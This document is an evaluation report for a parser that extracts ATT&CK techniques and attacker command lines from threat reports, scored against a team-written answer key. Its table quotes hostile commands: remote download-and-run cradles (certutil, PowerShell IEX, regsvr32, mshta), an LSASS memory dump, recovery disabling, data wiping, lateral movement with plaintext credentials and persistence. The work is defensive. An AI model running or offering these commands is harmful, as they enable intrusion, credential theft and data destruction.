# Report extraction against the answer key

Date: 2026-12-12. Key: data\report_answer_key (written by the team, development use).
Extractor: reports/report_parser.extract_all (program name matching from FYP-I, per passage, plus ATT&CK ids).

- Techniques: 18 of 18 found (recall 100%), 0 false positives (precision 100%).
- Command lines: 17 of 17 contain the expected text.

| Report | Technique | Expected | Found | Method | Command hit | Command |
|---|---|---|---|---|---|---|
| r01_loader.txt | T1105 | yes | True | program | True | `certutil.exe -urlcache -split -f http://203.0.113.7/upd.bin C:\ProgramData\upd.exe` |
| r01_loader.txt | T1547.001 | yes | True | program | True | `reg.exe add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v OneDriveSync /d C:\Progr` |
| r01_loader.txt | T1033 | yes | True | program | True | `whoami /priv` |
| r02_ransomware.html | T1490 | yes | True | program | True | `bcdedit.exe /set {default} recoveryenabled no It also stopped database services so files` |
| r02_ransomware.html | T1489 | yes | True | program | True | `net.exe stop "SQL Server (MSSQLSERVER)" /y Free space` |
| r02_ransomware.html | T1485 | yes | True | program | True | `cipher.exe /w:C:\` |
| r03_lateral.txt | T1021.002 | yes | True | program | True | `net.exe use \\10.20.0.15\ADMIN$ /user:CORP\svc_sql Summer2026` |
| r03_lateral.txt | T1047 | yes | True | program | True | `wmic.exe /node:10.20.0.15 process call create "C:\Windows\Temp\svc.exe"` |
| r03_lateral.txt | T1136.001 | yes | True | program | True | `net user support_tmp Pa55word! /add` |
| r04_creds.txt | T1003.001 | yes | True | program | True | `procdump64.exe -accepteula -ma lsass.exe C:\Windows\Temp\debug.dmp The dump` |
| r04_creds.txt | T1560.001 | yes | True | program | True | `rar.exe a -hpInfected2026 C:\Windows\Temp\d.rar C:\Windows\Temp\debug.dmp` |
| r06_ids_only.txt | T1053.005 | yes | True | program | True | `schtasks /create /tn "MicrosoftEdgeUpdateCore" /tr "C:\Users\Public\edge.exe" /sc minute /` |
| r06_ids_only.txt | T1197 | yes | True | attack_id |  | `` |
| r07_lolbins.html | T1218.005 | yes | True | program | True | `mshta.exe vbscript:Execute("CreateObject(""WScript.Shell"").Run ""powershell -w hidden"":c` |
| r07_lolbins.html | T1218.010 | yes | True | program | True | `regsvr32 /s /n /u /i:https://cdn.badsite.net/a.sct scrobj.dll Download cradle:` |
| r07_lolbins.html | T1059.001 | yes | True | program | True | `powershell.exe -nop -c "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.4` |
| r08_discovery.txt | T1482 | yes | True | program | True | `dsquery * -filter "(objectClass=trustedDomain)" -attr *` |
| r08_discovery.txt | T1090 | yes | True | program | True | `netsh interface portproxy add v4tov4 listenport=4444 connectaddress=10.1.1.5 connectport=3` |
